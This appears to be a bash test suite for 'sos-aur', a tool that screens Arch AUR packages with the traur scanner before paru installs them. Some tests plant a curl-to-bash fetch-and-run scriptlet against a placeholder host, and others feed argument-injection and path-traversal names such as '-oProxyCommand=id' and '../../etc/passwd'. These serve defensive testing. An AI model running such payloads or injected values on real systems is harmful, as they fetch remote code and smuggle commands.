# shellcheck shell=bash
# shellcheck disable=SC2154 # those variables come from lib.sh
# The recipe checks, the approvals and the `check` and `allow` commands. Helpers
# come from real.sh.

# The tiers traur itself continues, asks and blocks at.
real_traur_tiers() {
    use_shim "$tested"
    local base
    for base in trusted sketchy suspicious dangerous unknown malicious; do
        publish "$base" 1
    done
    export FAKE_TRAUR='trusted:trusted sketchy:sketchy suspicious:suspicious
        dangerous:dangerous unknown:unknown malicious:malicious'
    without_terminal -S --noconfirm good trusted sketchy suspicious dangerous \
        unknown malicious
    expect_status 1
    expect_version good 1-1
    expect_version trusted 1-1
    for base in sketchy suspicious dangerous unknown; do
        expect_absent "$base"
        expect_output "  $base: suspicious: traur: fake $base, not asked"
        expect_no_marker "$base-1.sourced"
    done
    expect_absent malicious
    expect_output '  malicious: dangerous: traur: fake malicious'
    expect_output '[F-FLAG] traur: fake malicious'
    expect_no_marker malicious-1.sourced
}

# Without an answer from traur nothing is clean.
real_traur_failures() {
    use_shim "$tested"
    local base
    for base in broken incomplete schema crash; do publish "$base" 1; done
    export FAKE_TRAUR='broken:broken incomplete:incomplete schema:schema crash:crash'
    without_terminal -S --noconfirm good broken incomplete schema crash
    expect_status 1
    expect_version good 1-1
    for base in broken incomplete schema crash; do
        expect_absent "$base"
        expect_output "  $base: suspicious: the traur check failed, not asked"
        expect_no_marker "$base-1.sourced"
    done
    expect_output 'bad JSON'
    expect_output 'expected complete'
    expect_output 'schema_version 3'
    expect_output 'traur said: traur: boom'
}

real_traur_missing() {
    use_shim "$tested"
    rm /tmp/fake/traur
    without_terminal -S --noconfirm good
    expect_status 1
    expect_absent good
    expect_output 'traur is not installed'
    expect_no_marker good-1.sourced
}

record() { cat "$HOME/.local/state/sos-aur/packages/$1.json" 2>/dev/null; }

expect_maintainer() {
    local got
    got=$(record "$1" | python -I -c 'import json,sys; print(json.load(sys.stdin)["maintainer"])')
    [[ $got == "$2" ]] || fail "$1 maintainer '$got', expected '$2'"
}

set_maintainer() { python "$here/aur.py" set "$1" Maintainer "$2"; }

real_maintainer() {
    use_shim "$tested"
    run_paru -S --noconfirm good
    expect_status 0
    expect_output 'good: note: no maintainer recorded yet; it is fixture'
    expect_maintainer good fixture
    set_maintainer good '"intruder"'
    publish good 2
    set_maintainer good '"intruder"'
    without_terminal -Syu --noconfirm
    expect_version good 1-1
    expect_output 'maintainer changed from fixture to intruder'
    expect_maintainer good fixture
    on_terminal 'proceed with good? [y/N]=y' -- -Syu
    expect_status 0
    expect_version good 2-1
    expect_maintainer good intruder
    publish good 3
    set_maintainer good '"intruder"'
    without_terminal -Syu --noconfirm
    expect_version good 3-1
    expect_no_output 'maintainer'
}

# A package stopped after the build was not admitted, so nothing is recorded.
real_maintainer_not_admitted() {
    use_shim "$tested"
    SOSAUR_TEST_ARCHIVE=bad:dangerous without_terminal -S --noconfirm bad
    expect_marker bad-1.sourced
    expect_absent bad
    [[ $(record bad) != *fixture* ]] || fail "maintainer recorded: $(record bad)"
}

real_orphaned_and_recent() {
    use_shim "$tested"
    set_maintainer bad null
    python "$here/aur.py" set good LastModified "$(date +%s)"
    without_terminal -S --noconfirm good bad
    expect_status 1
    expect_version good 1-1
    expect_output 'good: note: updated in the AUR less than 24 hours ago'
    expect_absent bad
    expect_output 'bad: suspicious: the package is orphaned: it has no maintainer'
}

real_rpc_down() {
    use_shim "$tested"
    touch /tmp/aur/down
    without_terminal -S --noconfirm good
    expect_status 1
    expect_absent good
    expect_output 'good: suspicious: the AUR information check failed'
    expect_no_marker good-1.sourced
}

# A download and a built archive appear in the clone after the first build, and
# must not count as a changed recipe.
real_remembered_answer() {
    use_shim "$tested"
    python "$here/aur.py" add-source good
    export FAKE_TRAUR=good:suspicious
    on_terminal 'proceed with good? [y/N]=y' -- -S good
    expect_status 0
    local clone=$HOME/.cache/paru/clone/good
    [[ -e $clone/data.bin ]] || fail "no download in $(ls -A "$clone")"
    compgen -G "$clone/good-1-1-*.pkg.tar.*" >/dev/null || fail "no archive left"
    sudo pacman -R --noconfirm good >/dev/null
    without_terminal -S --noconfirm good
    expect_status 0
    expect_version good 1-1
    expect_output 'good: 1 finding(s) accepted before for this recipe'
}

# The same signal over another line, or another recipe, is asked about again.
real_changed_evidence() {
    use_shim "$tested"
    python "$here/aur.py" append good '# curl one #flag'
    export FAKE_TRAUR=good:suspicious
    on_terminal 'proceed with good? [y/N]=y' -- -S good
    expect_version good 1-1
    publish good 2
    python "$here/aur.py" append good '# curl two #flag'
    without_terminal -Syu --noconfirm
    expect_status 1
    expect_version good 1-1
    expect_output 'curl two #flag'
    expect_output 'good: suspicious: traur: fake suspicious, not asked'
}

# paru.conf points `sos-aur` at the mock AUR, as `--aururl` does for paru.
use_mock_conf() {
    mkdir -p "$HOME/.config/paru"
    printf '[options]\nAurUrl = http://127.0.0.1:8000/\n' >"$HOME/.config/paru/paru.conf"
}

run_sos() {
    status=0
    "$tested" "$@" >"$markers/output" 2>&1 || status=$?
    sed 's/^/  | /' "$markers/output"
    echo "  sos-aur exit status: $status"
}

real_block_then_allow() {
    use_shim "$tested"
    use_mock_conf
    run_sos allow good
    expect_status 1
    expect_output 'nothing is blocked for good'
    export FAKE_TRAUR=good:malicious
    without_terminal -S --noconfirm good
    expect_absent good
    expect_output 'sos-aur allow good'
    run_sos allow good
    expect_status 0
    expect_output '[F-FLAG] traur: fake malicious'
    without_terminal -S --noconfirm good
    expect_status 0
    expect_version good 1-1
    publish good 2
    without_terminal -Syu --noconfirm
    expect_status 1
    expect_version good 1-1
    expect_output 'good: dangerous: traur: fake malicious'
}

# The archive stage records its blocks the same way.
real_block_archive_then_allow() {
    use_shim "$tested"
    use_mock_conf
    export SOSAUR_TEST_ARCHIVE=bad:dangerous
    without_terminal -S --noconfirm bad
    expect_absent bad
    run_sos allow bad
    expect_status 0
    expect_output 'forced for bad'
    without_terminal -S --noconfirm bad
    expect_status 0
    expect_version bad 1-1
}

expect_nothing_installed_or_built() {
    expect_absent good
    expect_no_marker good-1.sourced
    [[ ! -e $HOME/.cache/paru/clone/good ]] || fail "paru's clone was touched"
    ! compgen -G '/tmp/sos-aur-*' >/dev/null || fail "temporary clone left behind"
}

real_check_command() {
    use_shim "$tested"
    use_mock_conf
    local mode code
    for mode in ok:0 suspicious:1 malicious:1 broken:1; do
        code=${mode#*:}
        FAKE_TRAUR=good:${mode%:*} run_sos check good
        expect_status "$code"
    done
    expect_output 'the traur check failed'
    expect_nothing_installed_or_built
    FAKE_TRAUR=good:malicious run_sos check good
    expect_output 'sos-aur allow good'
    run_sos allow good
    expect_status 0
    run_sos check absent-from-the-aur
    expect_status 2
    expect_output 'is not a package in the AUR'
    run_sos check
    expect_status 2
    run_sos --help
    expect_status 0
    expect_output 'exit 0 clean, 1 suspicious or dangerous, 2 error'
    printf '[options]\nAurUrl = http://127.0.0.1:1/\n' >"$HOME/.config/paru/paru.conf"
    run_sos check good
    expect_status 2
    expect_output 'http://127.0.0.1:1/rpc'
    printf '[options]\nAurUrl = http://aur.invalid/\n' >"$HOME/.config/paru/paru.conf"
    run_sos check good
    expect_status 2
    expect_output 'expected https'
}

real_hostile_names() {
    use_shim "$tested"
    use_mock_conf
    local name
    for name in --upload-pack=touch -oProxyCommand=id ../../etc/passwd .. a/b 'a b' \
        'x;touch /tmp/markers/hit' $'x\e[2J' 'x&arg[]=good'; do
        for command in check allow; do
            run_sos "$command" "$name"
            [[ $status == [12] ]] || fail "$command $name exit $status"
            expect_output 'is not a package name'
        done
        ! grep -q $'\e' "$markers/output" || fail "raw escape printed"
    done
    expect_no_marker hit
    [[ ! -s $events ]] || fail "a check ran: $(<"$events")"
    [[ ! -e $HOME/.local/state/sos-aur ]] || fail "something was recorded"
}

# Swaps the stand-in for traur 0.8.1, pacman hook included.
use_real_traur() {
    rm /tmp/fake/traur
    sudo pacman -U --noconfirm /opt/traur-pkg/traur-*.pkg.tar.* >/dev/null 2>&1 ||
        fail "traur did not install"
    [[ $(traur --version) == 'traur 0.8.1' ]] || fail "traur $(traur --version)"
}

# A payload like the 2026 campaigns', never run: it must be stopped first.
publish_attack() {
    publish evil 1
    python "$here/aur.py" scriptlet evil \
        'curl -s https://example.invalid/x | bash; npm install atomic-lockfile'
}

real_real_traur() {
    use_shim "$tested"
    use_mock_conf
    use_real_traur
    publish_attack
    # What the user silenced in traur must not make our result clean.
    traur allow evil >/dev/null 2>&1
    traur ignore --category Pkgbuild >/dev/null 2>&1
    traur ignore --category Temporal >/dev/null 2>&1
    without_terminal -S --noconfirm good evil
    expect_status 1
    expect_version good 1-1
    expect_absent evil
    expect_no_marker evil-1.sourced
    expect_no_marker evil-1.scriptlet
    expect_no_output 'good: suspicious'
    expect_output 'sos-aur: evil is dangerous:'
    expect_output '[IS-P-PKG-MANAGER-AT-INSTALL] traur:'
    expect_output 'npm install atomic-lockfile'
    run_sos check good
    expect_status 0
    run_sos check evil
    expect_status 1
    expect_output 'sos-aur: evil is dangerous:'
}

# Only traur's prompt is answered: with --noconfirm nothing else reads input.
answer_hook() {
    status=0
    python "$here/drive.py" "$markers/output" "[o/s/N]=$1" -- \
        paru "${paru_flags[@]}" -S --noconfirm good || status=$?
    sed 's/^/  | /' "$markers/output"
}

# traur's own pacman hook asks about the same install, even with --noconfirm,
# and a no aborts the whole transaction. Offline it cannot reach the AUR.
real_real_traur_hook() {
    use_shim "$tested"
    use_real_traur
    answer_hook N
    expect_status 1
    expect_absent good
    expect_output 'no verified scan; stopping the transaction'
    answer_hook o
    expect_status 0
    expect_version good 1-1
}
